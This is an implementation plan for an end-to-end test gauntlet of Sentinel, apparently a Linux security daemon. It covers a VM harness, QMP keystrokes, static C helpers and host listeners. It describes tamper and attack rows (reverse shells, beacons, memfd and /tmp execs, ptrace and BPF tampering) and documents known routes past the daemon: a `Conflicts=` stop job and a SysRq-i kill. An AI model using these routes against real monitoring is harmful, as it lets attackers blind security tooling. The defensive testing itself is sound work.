# Sentinel S5 §4 — End-to-End Gauntlet Implementation Plan

> **Status (2026-12-04): not started.** Written against `6f7363c` (the tree after S5 §1–§3: 66 VM scenarios, `MAP_NAMES` 28, the `COMMITS` and `EVENTS` rings, `exe-on-root-gone` still `medium` in the code — the controller lowers it to `low` in §3 before its PR, and this plan assumes that) and the council re-run of §4 (`build/s5-staging/s4-v2.md`, 2026-12-04). It replaces the pre-§1 draft `build/s5-staging/2026-12-02-sentinel-s5-4-e2e-gauntlet.md` (28 tasks), whose good material is carried over and re-derived from the current code: the assets CD (xorriso, static helpers built on the host), the simulated beacon, the host listeners and the DNS stub, the virtio keyboard, the cursor/match/effect helpers, the per-row tests, the failure dump and the storm brake. Dropped from it: the golden disk, the `SIGKILL` lockdown row and its second kill, the exitrd assertion and the `systemctl stop` row as written.

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Close S5 §4 (4.0–4.4). `aios_sentinel.slice` refuses a manual stop. A gauntlet suite of its own (`tests/e2e/test_sentinel.py`) installs a fresh system from the newest ISO, then proves Sentinel on it — the shipped unit, kernel, Secure Boot and `lockdown=integrity` — in spec 4.3's order: a boot-filtered quiet start; every §14 detection row and every S5a re-check, each asserted by rule id **and** the row's pid or token, and by its effect; a table-driven refusal sweep of every tamper path the daemon refuses; the idle budget; a real kill of the release daemon through QEMU's SysRq-i with the lockdown probed from a service that outlives it; and a clean reboot whose lockdown is probed after `systemd-shutdown`'s final broadcast. After every row until the SysRq row, global invariants prove the daemon the gauntlet started with never restarted.

**Architecture:** Host side (`tests/e2e/`): `vm.py` gains a gauntlet configuration (`build/e2e/gauntlet/`, a virtio keyboard and a QMP socket), the assets image as a second CD-ROM on boots from the disk, and a small QMP client (`Qmp.send_key`). `test_e2e.py`'s install is extracted into `install_from_iso`, shared by the base suite's test_01 and the gauntlet's fixture, and retried only when it failed at a step that downloads. `hostnet.py` holds TCP listeners that count the connections they *accept* and an NXDOMAIN DNS stub on a free port (never 5353). `assets.py` compiles static C helpers on the host (`gauntlet/src/*.c`, one output protocol: `GAUNTLET pid=… token=…`, `GAUNTLET-OK`, `GAUNTLET-ERR <step> errno=<n>`) and packs them with the guest drivers (`gauntlet/drivers/*.py|*.sh`) into a Rock Ridge ISO 9660 image. `rows.py` holds the row mechanics, unit-tested without a VM: tokens, the shell lines (user rows in the user's own slice through `systemd-run --user --scope`, nested in a transient user service), the helper protocol, the alert cursor (hash and timestamp of the newest alert, read through `sentinel alerts --json`), `Row`/`Expect`/`AlertWatch` (poll, settle, nothing else carries the row), the global invariants, the storm brake, the refusal table, the budget/SysRq/shutdown/beacon arithmetic and the failure dump. Guest side: timing rows run as guest drivers that timestamp their own steps and print one JSON line (the beacon's log, `budget.py`, `sysrq_probe.py`, `shutdown_probe.py`).

**Tech Stack:** Python 3.14 + pytest 9.2 (hash-pinned venv, `-p pytester`), QEMU/KVM + OVMF Secure Boot + swtpm (existing harness) + QMP, C (gcc `-static`, glibc `libc.a`, `linux/bpf.h`), xorriso 1.5.8 (`-as mkisofs -r`), bash + bats, systemd 262 on the guest (`systemd-run --user --scope`, `resolvectl`, `udevadm wait`), the installed AIOS guest (Python 3 from `systemd-ukify`'s dependencies, bash `/dev/tcp`, btrfs-progs, e2fsprogs, kmod).

**Spec:** `build/s5-staging/s4-v2.md` (the council-revised §4, binding). Background: `docs/superpowers/specs/2026-12-02-sentinel-s5-design.md` §0, §1.8, §2.8, §3; the core design `docs/superpowers/specs/2026-11-12-sentinel-core-design.md` §13 (budget), §14 (gauntlet table), §17.10. Format and conventions: `docs/superpowers/plans/2026-12-04-sentinel-s5-3-detection-accuracy.md`.

**Branch.** Create `s5/4-e2e-gauntlet` from `s5/3-detection-accuracy` once §3's review fixes (and the `exe-on-root-gone` → `low` change) are committed; the PR targets `s5/3-detection-accuracy` (stacked, spec §0):

```bash
git switch s5/3-detection-accuracy && git switch -c s5/4-e2e-gauntlet
```

**Binding amendments (2026-12-04, plan writer; they override any task text that conflicts — the controller confirms or overrules the open questions in 12):**

1. **Order.** Task 1 (4.0, the slice), Tasks 2–5 (harness: pass counting, the gauntlet VM, QMP, the shared install), Task 6 (host side), Tasks 7–12 (assets: helpers, drivers, image), Tasks 13–15 (`rows.py`), Task 16 (Make), Task 17 (the suite and the quiet start), Tasks 18–23 (rows in spec 4.3's order), Task 24 (the exitrd, open question 12a), Task 25 (the reboot row), Task 26 (verification and docs). No VM runs before Task 26: every task is verified by `make e2e-unit` and by collecting the suite.
2. **The spec text.** The spec's §4 is s4-v2 verbatim; the controller commits it with this plan, as for §3. Task 26 adds §4.5 (implementation notes and known limits) and 4.4's §14/§15/§17 updates.
3. **Fresh install, no golden disk.** The gauntlet's module fixture prepares `build/e2e/gauntlet/` (its own disk, firmware variables, TPM state, transcript), installs the newest ISO with the base suite's install path (`install_from_iso`, Task 5), and runs every row in that installation: rows 1–6 in its first boot, row 7 across one reboot. `make e2e` runs the base suite, then the gauntlet; `make e2e-gauntlet` only the gauntlet. The base suite's VM, its nine tests and their order are unchanged.
4. **Flake hardening (s4-v2 4.1, controller request).**
   - Retries only where the network is involved: the install, when it failed at its preflight's mirror check or in its bootstrap's downloads (steps 1 and 9), starts over on a fresh disk, at most 3 attempts (`install_from_iso`); the base suite's test_01 gets the same. Nothing else is retried: a row that fails, fails.
   - No row touches the package mirrors. The live-config row uses `sentinel load-generation` (no download) instead of `aios apply` (whose `pacman -Syu` needs the mirrors); the benign workload clones the local manifest repository; the DNS row sends lookups only to the host's stub and reverts the link afterwards. Every network row talks to `10.0.2.2` (QEMU's host address) and nothing else.
   - The host counts connections it *accepted*, never the guest's attempts. Timing rows timestamp themselves in the guest; the serial console only starts them and reads one JSON line.
   - Every wait is a bounded poll (`rows.wait_until`, `AlertWatch`), except the settle window and the probes' own schedule.
   - A failed row's shell is interrupted (Ctrl-C) and resynchronised before its dump, so the next row starts clean.
   - At most four automatic actions in any minute (`StormBrake`), one under the daemon's default `storm_brake` of 5.
5. **User rows run in a scope.** s4-v2 4.1: `systemd-run --user --scope`. A scope cannot be made in another user's manager from the root shell, so the line is nested: `systemd-run --user --machine=tester@ … -- systemd-run --user --scope --unit=<token> -- ARGV` — a transient service in the user's manager whose process moves itself into `user@1000.service/app.slice/<token>.scope` and becomes ARGV (`rows.user_cmd`). The quiet start checks it in the VM first (uid 1000, cgroup ending in `.scope`); the reverse-shell row checks the quarantine record's origin (`.scope`, `deadlineNs: null`). A frozen user shell is a *child* of the scope's first process (`sh -c '… & wait'`, as from a terminal), so the scope keeps a process while the shell sits in the quarantine (open question 12d). One row (`test_305`) runs a reverse shell deliberately as a `system.slice` service to exercise §2.3's deadline; the live-config row does it again after lowering the timeout.
6. **Alerts come from `sentinel alerts --json`.** Since §2.6, `ListAlerts` serves the whole hash-chained store (a store snapshot read off the lock), not the old in-memory ring, so a daemon restart forgets nothing. The guest driver `alerts.py` asks with `--since` (the cursor's timestamp minus 60 s, since alerts are stamped at raise time and may land slightly out of time order) and keeps the records after the cursor's hash, one compact line each (no `context`, `ancestors`, `prev_hash`) — the serial console stays short and the reply stays far below `sentinel-client`'s 16 MiB `MAX_REPLY`.
7. **Boot filtering.** Alerts carry no boot id. "This boot" is `ts ≥` the boot's start (`/proc/stat` `btime`, in the daemon's ISO format); the shutdown's alerts are those between the guest's clock just before `systemctl reboot` and the next boot's start (`alerts.py since-boot`, `alerts.py window`). A clock step between them is a §4.5 limit.
8. **The SysRq row (4.3 step 6) carries the PrivateTmp re-check.** s4-v2 3's "a `PrivateTmp` service exec from `/usr` is allowed while the lockdown checks run" needs a real lockdown, and the only ones are the SysRq gap and the shutdown. The SysRq probe therefore runs with `PrivateTmp=yes` and `ProtectSystem=strict` (a mount namespace copy with new mount ids, which the pre-§3 `mnt_id` check refused): during the gap `/usr/bin/true` runs and its copy in `/run` is refused. Step 3's PrivateTmp row (`test_303`) checks the same service shape outside a lockdown (its `/tmp` exec matches `exec-tmp`, its `/usr` exec raises nothing).
9. **The probes are not the row's.** The SysRq probe unit is named `gauntlet-sysrq-probe.service` and gets no token in its argv: the lockdown's refusals of its execs and connects reach the daemon's ring and may surface after the restart; they are counted (`lockdown-gap`), and must not trip the row's settle check. Its own report is a file in `/run/gauntlet-probe/` and one console line.
10. **Global invariants (s4-v2 4.2).** Captured at the end of the quiet start: the daemon's `MainPID` and `ExecMainStartTimestampMonotonic`, and the alert cursor. After every row until the SysRq row the `row_guard` fixture checks `NRestarts=0`, the same `MainPID` and start time, `ActiveState=active`, and no `unclean-restart`, `sensor-overflow` or `lockdown-gap` since that cursor; a breach fails that row's teardown once and the check then stops (later rows are not blamed for it). The SysRq row ends them.
11. **Risky steps (flagged; each fails loudly, never passes falsely).**
    - *SysRq-i re-login* (Task 23): SysRq-i SIGKILLs every process but PID 1 — journald, logind, dbus-broker, polkit, the getty, the user manager, the harness's own shells — and sets the kernel's console loglevel to 8. The probe resets the loglevel first thing after its restart, the harness waits for the probe's console line (≥ 7 s after the kill, by which time the getty, logind and journald have been restarted), then sends a CR for a fresh `login:` prompt and logs in again (`run0` needs dbus-broker and polkit back through socket and bus activation). A failure there is a `SerialTimeout` naming the console's last output.
    - *Shutdown-probe timing* (Task 25): the probe relies on the manager leaving it alone until `systemd-shutdown` (`DefaultDependencies=no` in a slice of its own with `DefaultDependencies=no`, as `aios_sentinel.slice`), on the network staying configured after NetworkManager stops (NetworkManager leaves devices up on exit), and on `systemd-shutdown` waiting for it (it waits up to 90 s for processes it signalled; the probe exits at ~7.5 s). A wrong assumption shows as a missing `GAUNTLET-SHUTDOWN` line or a failed early positive control.
    - *The RSS budget* (Task 22): the daemon maps the `EVENTS` (8 MiB) and `COMMITS` (4 MiB) rings; their pages count in `VmRSS` (as `RssFile`) once mapped and touched, the data pages possibly twice (a BPF ring maps its data area twice for wrap-around). §3's storm measured ~68.6 MB (65.4 MiB) in a debug build. The row asserts §13's 64 MiB unchanged and prints `RssAnon`/`RssFile`/`RssShmem`; if it fails, the measurement goes to the controller (budget versus ring sizes), the assertion is not loosened in the harness.
12. **Open questions for the controller (the plan follows the stated default until told otherwise).**
    - **(a) The exitrd exists.** s4-v2 4.3 step 7 and §2.8 say AIOS ships no exitrd, and the row asserts `/run/initramfs/shutdown` absent. But mkinitcpio 42 (a core package) ships `mkinitcpio-generate-shutdown-ramfs.service`, wanted by `reboot`/`poweroff`/`halt`/`kexec.target`, and `/usr/lib/tmpfiles.d/20-mkinitcpio.conf` creates its config at every boot (`HOOKS=(sd-shutdown)`): every reboot builds `/run/initramfs/shutdown`, and S4's notes record the e2e VM entering it. Inside the exitrd, PID 1 runs a *copy* of systemd-shutdown, which §1's guard does not exempt (it may not unmount the pins' bpffs) and the lockdown does not exempt either. **Default: Task 24 masks the generator in the default manifest's `[services] mask`**, which makes §2.8 true and leaves the shutdown to `systemd-shutdown` itself (root remounted read-only, as without an exitrd); the probe records whether `/run/initramfs/shutdown` exists at the broadcast and the row asserts it does not. Alternative: drop Task 24, keep the exitrd, and assert it ran (`Successfully changed into root pivot.` with the console loglevel raised) and §2.8 is rewritten.
    - **(b) Dependency stop jobs.** s4-v2 4.0 says that with `RefuseManualStop=yes` on the slice "neither `systemctl stop aios_sentinel.slice` nor any dependency stop job reaches the daemon". systemd refuses only a stop *requested* for a `RefuseManualStop` unit (the transaction's anchor); a stop pulled in by another unit's start — `systemd-run -p Conflicts=aios-sentinel.service true`, or `Conflicts=aios_sentinel.slice` — is still enqueued, propagates to the unit (members `Requires=` their slice), and ends as s4-v2's Critic described (SIGTERM and SIGKILL refused, the unit `failed`, the daemon running on unsupervised). **Default: Task 1 closes the manual stop; the dependency route is a §4.5 known limit, and no row exercises it** (it would leave the unit failed for every later row). A fix needs something systemd does not offer (there is no "refuse any stop"), so it is the controller's call whether S6 takes it.
    - **(c) Keyboard and QMP only on the gauntlet's VM.** The base suite's QEMU command line is unchanged (no virtio keyboard, no QMP), so its pinned install/later difference (`1 + 4 + 2`) and its nine tests stay as they are.
    - **(d) A scope's only process cannot be released.** A freeze moves the shell out of its origin cgroup; systemd stops a scope (and removes its cgroup) once it is empty, which a service tolerates while its main process lives. `action::release` then ignores the failed move back (`let _ = k.cgroup_attach(…)`), has already thawed the process, and fails on `rmdir` of the still-populated quarantine (EBUSY). So a reverse shell that was the only process of its scope — `systemd-run --scope bash -i …`, s4-v2's own user-row shape — cannot be released. **Default: the reverse-shell row starts the shell as a child of the scope's first process (amendment 5), so the release path is tested where it works, and the limit goes to §4.5.** A fix (release into the origin's nearest existing ancestor, or re-create the scope) is product work outside this plan.

13. **Controller decisions on 12 (2026-12-04): every default confirmed.** (a) The exitrd generator is masked (Task 24) and s4-v2's wording is corrected in the spec. (b) A `Conflicts=`-driven stop is a §4.5 known limit, no row. (c) The reverse-shell row runs the shell as a child so the frozen scope is not emptied; the product fix (release of a scope whose only process is frozen) is a §4.5 open item. (d) The virtio keyboard and QMP socket are on the gauntlet VM only. (e) The 64 MiB RSS budget stands; the gauntlet measures the installed release build, and a breach is reported, not waived.

14. **Controller decision after gauntlet run 1 (2026-12-04): the RSS budget is the daemon's own memory.** Core spec §13's 64 MiB applies to `RssAnon + RssShmem`. `VmRSS`, whose `RssFile` holds the `EVENTS` and `COMMITS` ring mappings, is reported in the budget row's message and in `budget.json`, not limited (`rows.own_rss_kib`, `rows.budget_summary`). Run 1 measured `VmRSS` 71.6 MiB: 41.6 MiB anon, 30.0 MiB file, 0 shmem. This refines 11's and 13(e)'s whole-`VmRSS` reading; spec §4.3 item 5 says the same.

15. **Gauntlet run 2 (2026-12-04) and its fixes.** Row 700 first ran on the installed system in run 2 and found three things, fixed on this branch as Task 26 Step 4 says (each with a test first): the harness's shutdown probe held its tty across the serial getty's hangup (`c00c386`); the unit's `LogsDirectory=` gave it `Requires=var-log.mount`, so every shutdown stopped it (P4, `126bd35`: the unit drops it, the alert store makes its directory 0700, bats pins no stop-pulling directive); systemd-shutdown's private remount raised `bpffs-tamper` (P5, `7fe0bb9`). Step 2's counts are now `make e2e-unit` 134 passed, `sentinel-pkgbuild.bats` 17 tests and `vmtest all` 67/67 (run 1's fix added `guard_cgroup_restart`). Spec §4.5 records the run.

**Gates (every task, before its commit):**

```bash
make check                                                     # both workspaces, shellcheck, bats, unit-check, e2e-unit
$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py
$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py    # from Task 17 on
```

`PYTEST` is what the Makefile resolves: `python3 -m pytest` when the system has pytest, otherwise `build/venv/bin/pytest` (`make tools` creates it); set `PYTEST=build/venv/bin/pytest` in the shell first on a host without `python-pytest`. Nothing here needs root on the host. The unit tests compile the C helpers with the host's `cc -static` (Arch's `glibc` ships `libc.a`) and skip the one image test when `xorriso` is absent; the counts below assume xorriso is installed. Task 1 adds `$BATS tests/bats/sentinel-pkgbuild.bats`; Task 24 `cd aios-cli && cargo test --workspace --all-features` (also in `make check`). The VM suites, `vmtest all`, `make iso SUDO=` and `make e2e` run in Task 26. This plan never edits `sentinel/`: rows quote only the alert shapes, rule ids and CLI output listed in the contract below. Commit trailers are exactly:

```
Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
```

---

## Shared contract reference

Verified against `6f7363c` and the dev host (systemd 262, mkinitcpio 42.2, xorriso 1.5.8, Python 3.14). Edit sites are given as `file:line` **and** quoted text; find them by the text, as earlier tasks shift the lines.

### The e2e harness today

| Fact | Where |
|---|---|
| `machine` is a **module** fixture: `vm.prepare(E2E_INSTALL)`, `vm.start(install=True)`; teardown `vm.stop()`, then deletes `CONFIG.disk` and `CONFIG.tpm_dir` when every test of the module passed and `--keep-vm` is off (`should_delete_vm(keep_vm, passed, total)`) | `tests/e2e/test_e2e.py:202-217`, `:195-199` |
| `test_01` is the install, inline: `choose_boot_entry(serial, ISO_SERIAL_TITLE, ISO_SERIAL_KEY, BOOT_TIMEOUT)`, `expect_install` of `step 1/13: preflight`, `gen-0001 built in /mnt/aios-top`, `installation complete`, `rebooting into AIOS`, then `machine.restart_from_disk()` | `test_e2e.py:220-229` |
| `INSTALL_FAILURE = r"aios-install: (?:error: \|step \d+ \([^)\n]*\) failed)[^\n]*\n"`; `expect_install` = `expect_unless(serial, pattern, INSTALL_FAILURE, timeout)`, which raises `SerialFailure` whose message **starts with** the failure line | `test_e2e.py:41`, `:79-82`; `serial.py:213-222` |
| The installer's network steps: step 1 `preflight` runs `check_network` (`error: no network: https://geo.mirror.pkgbuild.com is unreachable (Wi-Fi: iwctl)`, `error: no CachyOS mirror answered (…)`, then `die "the package mirrors are unreachable"`) and changes nothing on the disk; step 9 `bootstrap` pacstraps from the mirrors. The 2026-12-04 S2 run failed at step 1 on QEMU user networking (`build/s5-staging/s2-e2e.log`) | `installer/aios-install:173`, `:192`, `:310`; `installer/lib/network.sh` |
| `Machine(vm)`: `.serial` (the current power-on's), `restart_from_disk()` (`wait_until_off(SHUTDOWN_TIMEOUT)`, `vm.start(install=False)`), `boot()` (`unlock_luks`, `login_root_shell`), `reboot()`, `gen()` | `test_e2e.py:85-131` |
| The incremental xfail is keyed on `item.parent`; passes are counted on `item.parent._aios_passed` **only for incremental items** (an early `return`) | `tests/e2e/conftest.py:23-40` |
| `qemu_argv(cfg, *, install)`: no input device and `-monitor none`; the install boot adds `-drive …id=cd0,media=cdrom…`, `-device ide-cd,drive=cd0,bootindex=1`, `-fw_cfg`, `-no-reboot`; every boot `-netdev user,id=net0` (the host is `10.0.2.2` in the guest), `virtio-rng-pci`, the serial chardev. A unit test pins `len(install) - len(later) == 1 + 4 + 2`. No QMP anywhere | `tests/e2e/vm.py:108-153`; `test_harness_unit.py:177-198` |
| `Vm.prepare` unlinks disk, vars, serial socket, install.conf **and the transcript**, wipes the TPM dir, `qemu-img create`; `Vm.start(*, install)` unlinks the TPM and serial sockets, starts swtpm and QEMU, connects the console | `vm.py:237-268` |
| `missing_requirements(cfg, which)` names missing QEMU/qemu-img/swtpm/OVMF/KVM, a missing ISO, and a workdir too long for the unix sockets (`UNIX_PATH_MAX = 107`) | `vm.py:189-206` |
| Login: `tester` on the serial getty (`aios-e2e login: `), `exec bash`, `run0 bash` (a transient unit in `system.slice`), then `stty -echo; dmesg -n 1; PS1=; …` | `serial.py:295-311` |
| `Shell.run(cmd, timeout) -> Result(rc, output)` by numbered sentinels (stale output of an interrupted command is skipped); `check` raises on rc ≠ 0; `send_only` types without waiting | `serial.py:253-275` |
| `make e2e-unit`: `$(PYTEST) -p no:cacheprovider -q tests/e2e/test_harness_unit.py` (37 tests); `make e2e`: `cd tests && $(PYTHON) -m e2e.vm`, then `$(PYTEST) -p no:cacheprovider -v -rs tests/e2e/test_e2e.py $(E2E_ARGS)`; `BASH_SCRIPTS` is shellchecked `-s bash`; `UNITS` (including `aios_sentinel.slice`) go through `systemd-analyze verify` in `unit-check` | `Makefile:118-120`, `:218-223`, `:26-28`, `:34-36`, `:109-116` |

### What the rows read from Sentinel

| Fact | Where |
|---|---|
| `sentinel alerts [--since 1h\|ISO] [--min SEV] [--limit N] --json` prints pretty JSON of `ListAlerts`, which reads the **whole store** (rotated files, then the live one) from a snapshot taken off the daemon lock; `--since` keeps `ts >= since` (string compare), `--limit` the newest N. A reply over 16 MiB fails (`MAX_REPLY`) | `sentinel/crates/sentinel/src/main.rs:109-147`; `client.rs:50-65`; `sentineld/src/varlink.rs:169-205`, `:260-281`; `sentinel-client/src/lib.rs:55` |
| `Alert { id, ts ("2026-11-12T16:42:51.123Z", UTC), rule, severity, action, mode, outcome, message?, process? {pid, exe, argv?, uid, unit?}, ancestors?, event, context?, prev_hash, hash }` | `sentineld/src/alert.rs:10-45` |
| Self-guard: `rule = "self-guard"`, critical, `outcome = "denied"`, `event.guard` ∈ `file signal ptrace bpf-load bpf-fd umount cgroup mount rlimit oom-adj perf loader kill-switch pivot-root sched cgroup-v1 cgroup-v1-mount`, `process` = the actor (PID 1 for `systemctl kill`) | `daemon.rs:879-893`; `sentinel-common/src/wire.rs:714-822` |
| Lifecycle alerts: `unclean-restart` critical, `event = {on: "start", sinceHeartbeatMs}`; `lockdown-gap` critical, `event = {on: "lockdown", gapMs, total, counts: {connect, exec, sendmsg, slot3…slot6, probe}}`, raised only when the gap exceeds `lockdown_after`; `sensor-overflow` high (`event.ring` `events` or `commits`); `restart-config-ignored`, `restart-snapshot-missing` critical; the journal line `sentineld: restart: running from this boot's snapshot (generation gen-NNNN)` | `daemon.rs:920-934`, `:1121-1130`; `main.rs:350-363`, `:549-556`; `lockdown.rs:55-90` |
| `config-changed` critical, `event = {on: "config", generation, commit, changes}`, raised when the rules or the config changed; `quarantine-expired` high, `outcome = "killed"`, `action = "kill"`, `event = {on: "quarantine", quarantine, cgroup, pids, timeout}` | `daemon.rs:347-366`, `:576-612` |
| `exe-on-root-gone` (medium in the code at `6f7363c`; **low** after the controller's §3 change, assumed here) when an `exe_on` path stops being a filesystem root (the shutdown unmounts `/tmp`) | `daemon.rs:1052-1064` |
| Detectors: `rule = "beacon"`, `event = {on: "connect", detector: "beacon", dest, port, count, cov}`, `process` = the connecting process; `rule = "dns-tunnel"`, `event.domain` = the registered domain (psl's default rule makes `<token>.test` one) | `engine.rs:543-595` |
| Default rules the rows hit: `exec-memfd` critical deny, `exec-deleted` high deny, `exec-shm` high deny, `exec-tmp` medium deny `mode = "audit"` (`would-deny`) on `/tmp`, `/var/tmp`; `reverse-shell` high freeze; `ld-preload` medium (an `LD_PRELOAD`/`LD_AUDIT` library outside `/usr`, judged lexically); `ptrace-other`, `input-read`, `uinput-open` high; `module-load` medium (memory or off-`/usr` loads), `module-autoload-user` medium (`except uid = [0]`, the effective uid); `user-listener`, `persistence-write` medium | `manifest/sentinel/rules/default.toml`; `sentineld/src/proc.rs:99-175` |
| A freeze makes `/sys/fs/cgroup/aios-sentinel.slice/q-<alert-id>` and the record `/run/aios-sentinel/quarantine/<alert-id>.json` (camelCase `Quarantine`: `original` {pid: cgroup}, `deadlineNs` — `null` unless a process came from a `.service`); `Release` and `Kill` remove it | `action.rs:9-50`; spec §2.3 *As built* |
| CLI: `sentinel quarantine release <id>` → `released <id>`; `kill <id>` → `killed <id>`; `sentinel verify` → `alert chain is intact (N record(s))`; `sentinel load-generation GEN DIR [--config FILE] [--commit C]` sends `LoadGeneration` (root) and prints each change line, or `no rule changes` | `sentinel/src/main.rs:190-245` |
| `LoadGeneration` with a config: tightening steps apply now, the rest after a reboot, worded by `sentinel_rules::diff::config_summary` in field order (`lockdown_after` before `service_freeze_timeout`): `[sentinel] lockdown_after 5s → 10s (after reboot)`, `[sentinel] service_freeze_timeout 30s → 10s (now)`; the snapshot is rewritten. The rendered `/etc/aios/sentinel/sentinel.toml` starts `# Written by aios. Do not edit.` and holds `lockdown_after = "5s"` and `service_freeze_timeout = "30s"` lines (defaults) | `daemon.rs:257-367`; `sentinel-rules/src/diff.rs:106-232`, `config.rs:28-44`; `aios-render/src/sentinel.rs:15-22`, `tests/sentinel.rs:16`, `:71` |
| Kill switches refused: write-opens of `/proc/sysrq-trigger`, `hard_offline_page`, `soft_offline_page` (`kill-switch`). `/proc/sys/kernel/sysrq` is **not** guarded; base sets `kernel.sysrq = 0`; §1.8 lists "the physical SysRq keys once root raises `kernel.sysrq`" as out of scope. SysRq-i (`send_sig_all(SIGKILL)` → `do_send_sig_info(…, SEND_SIG_PRIV, …)`) passes no `task_kill` hook | `sentineld/src/loader.rs:1404-1411`; `base/sysctl.d/90-aios-hardening.conf:12`; spec §1.8 |
| Read-mode procfs access to the daemon passes unreported (plan amendment 14); attach mode is refused. A move of the daemon is refused **at the write** of its pid into another cgroup's `cgroup.procs` (`guard_cgroup_move` on `inode_permission`); `oom_score_adj` at the write-open | `wire.rs:720-723`, `:743-747`; `sentinel-ebpf/src/guard.rs:592-652` |
| The heartbeat beats every 500 ms; the lockdown holds while `HEARTBEAT[0] != 0` and `now - HEARTBEAT[0] > lockdown_after_ns` (5 s by default); it refuses exec off `/usr`'s filesystem and non-loopback connects and sends, except PID 1 running systemd-shutdown | `sentineld/src/main.rs:25`; `sentinel-ebpf/src/engine.rs:9-21`; `sentinel-ebpf/README.md:259` |

### The unit, the slice and the shutdown

| Fact | Where |
|---|---|
| `aios-sentinel.service`: `DefaultDependencies=no`, `RefuseManualStop=yes`, `IgnoreOnIsolate=yes`, `Slice=aios_sentinel.slice`, `TimeoutStopSec=5s`, `Restart=always`, `RestartSec=1`, `OOMScoreAdjust=-1000`, `ExecStart=/usr/bin/sentineld --home-binds /etc/aios/sentinel/home-binds` | `packaging/aios-sentinel/aios-sentinel.service` |
| `aios_sentinel.slice`: `[Unit]` `Description=`, `DefaultDependencies=no`, `IgnoreOnIsolate=yes` — **no `RefuseManualStop`** | `packaging/aios-sentinel/aios_sentinel.slice` |
| bats pins the unit's slice, `IgnoreOnIsolate`, `TimeoutStopSec`, `OOMScoreAdjust`, and the slice's `DefaultDependencies=no`, `IgnoreOnIsolate=yes`, no `Conflicts`/`Before`/`StopWhenUnneeded` (14 tests) | `tests/bats/sentinel-pkgbuild.bats` |
| `RefuseManualStop=` (systemd.unit(5)): "explicit … termination requested by the user is denied, however if it is … stopped as a dependency of another unit, … termination will succeed" | systemd 262 |
| The default manifest masks `systemd-soft-reboot.service` (`[services] mask`), pinned by `default_manifest_masks_soft_reboot`; the validator refuses only the core units there | `manifest/manifest.toml:41`; `aios-cli/crates/aios-manifest/tests/default_manifest.rs:227-241`; spec §2.2 *As built* |
| mkinitcpio 42.2 ships `mkinitcpio-generate-shutdown-ramfs.service` (`ConditionPathExists=/run/initramfs/mkinitcpio-shutdown.conf`, `Before=shutdown.target`, wanted by `halt`/`kexec`/`poweroff`/`reboot.target`) and `/usr/lib/tmpfiles.d/20-mkinitcpio.conf` (`f+ /run/initramfs/mkinitcpio-shutdown.conf … HOOKS=(sd-shutdown)`); `sd-shutdown` copies `systemd-shutdown` to the exitrd's `/shutdown` | `pacman -Ql mkinitcpio` on the dev host; `/usr/lib/initcpio/install/sd-shutdown` |

### Host and guest facts the harness relies on

- QEMU user networking: the guest reaches the host's `127.0.0.1:<port>` at `10.0.2.2:<port>`; a host port ≥ 1024 needs no root. On the dev host mDNS responders hold UDP 5353: the DNS stub binds port 0 and the row passes the port to `resolvectl`.
- `gcc -static -O2 -std=gnu11 -Wall -Wextra -Werror` links against glibc's `libc.a` into an ELF with no `PT_INTERP`; `memfd_create(MFD_CLOEXEC|MFD_EXEC)` and `<linux/bpf.h>` compile. `xorriso -as mkisofs -quiet -r -V AIOS_GAUNTLET -o X.iso DIR` builds an image whose Rock Ridge modes make every file readable and every executable executable by everyone.
- QMP: `-qmp unix:PATH,server=on,wait=off`; the greeting is `{"QMP": {…}}`, then `{"execute": "qmp_capabilities"}` → `{"return": {}}`; `send-key` takes `keys: [{"type": "qcode", "data": "alt"}, …]` and `hold-time` (ms); events (`{"event": …}`) may interleave with replies. With `kernel.sysrq` including 64 (`SYSRQ_ENABLE_SIGNAL`), alt+SysRq+i on a guest keyboard runs `sysrq_handle_kill` (SIGKILL to every process but PID 1, then `console_loglevel = CONSOLE_LOGLEVEL_DEBUG`); writing the sysctl registers the SysRq input handler if it was off.
- `systemd-run --pipe --wait` passes stdio through and exits with the main process's status; `--user --machine=tester@` reaches the user's own manager (transient units in `user@1000.service/app.slice/`); `--scope` moves the calling process into a new scope and execs the command, so the outer service's main process *is* the command.
- `systemd-shutdown` (systemd 262) sends SIGTERM (and SIGHUP to processes with a controlling tty) to every process but PID 1 and kernel threads, waits up to 90 s for them, then SIGKILLs the rest; units with `DefaultDependencies=no` in a slice without default dependencies are not stopped by the manager before it.
- Python 3 is on every installed system (`systemd-ukify` depends on it); so are `chattr` (e2fsprogs), `btrfs`, `unshare`, `modprobe`, `git`, `usbguard`, `resolvectl`, `ip` (the installed package list of the S3 run, `build/s5-staging/pkglist-04.txt`).

### Names this plan introduces (use them exactly)

| Kind | Names |
|---|---|
| `vm.py` | `VmConfig.gauntlet`, `VmConfig.qmp_socket`; `qemu_argv(cfg, *, install, assets=None)`; `gauntlet_config(base)`; `Vm(cfg, assets=None)`, `Vm.assets`, `Vm.qmp()`; `Qmp` (`connect`, `execute`, `send_key`, `close`), `QmpError` |
| `conftest.py` | `item.rep_setup` / `rep_call` / `rep_teardown`; `_aios_passed` for every test; `_aios_any_failed` |
| `test_e2e.py` | `NETWORK_FAILURE`, `INSTALL_ATTEMPTS`, `is_network_failure`, `run_install`, `install_from_iso` |
| `hostnet.py` | `AcceptCounter(hold=False, host="127.0.0.1")` (`.port`, `.accepted`, `.close()`); `parse_question`; `nxdomain_reply`; `DnsStub(host="127.0.0.1")` (`.port`, `.names`, `.count_under`, `.close()`); `HostNet` (`.beacon`, `.probe`, `.shutdown`, `.shells`, `.dns`, `.close()`) |
| `assets.py` | `GAUNTLET_DIR`, `SRC_DIR`, `DRIVERS_DIR`, `VOLUME = "AIOS_GAUNTLET"`, `CFLAGS`; `helper_names`, `compile_helper`, `is_static_elf`, `sha256sums`, `stage`, `build_iso`, `build_assets`, `static_link_works`, `tool_problems`; `python -m e2e.assets --check-tools` |
| C helpers (`gauntlet/src/`) | `gauntlet.h` (`announce`, `ok`, `fail`, `usage`, `copy_fd`, `GAUNTLET_REFUSED = 3`); `marker`, `try_exec`, `memfd_exec`, `tmpfile_exec`, `open_dev`, `listen_any`, `try_write` (`create`, `open`, `write`), `ptrace_attach`, `bpf_tamper` (`map-ids`, `obj-get`, `prog-kprobe`), `beacon` |
